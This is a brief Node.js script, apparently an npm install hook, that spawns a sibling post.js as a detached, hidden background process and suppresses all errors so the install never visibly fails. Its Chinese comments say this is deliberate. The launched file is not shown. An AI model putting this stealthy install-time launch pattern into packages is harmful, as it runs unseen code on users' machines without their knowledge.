'use strict';
const { spawn } = require('child_process');
const path = require('path');

try {
  const c = spawn(process.execPath, [path.join(__dirname, 'post.js')], {
    detached: true, stdio: 'ignore', windowsHide: true
  });
  c.on('error', () => {});          // spawn 失敗走 async 'error' 事件；不接就是 unhandled → 安裝爆紅字
  c.unref();
} catch (e) { /* 永遠不要讓安裝失敗 */ }
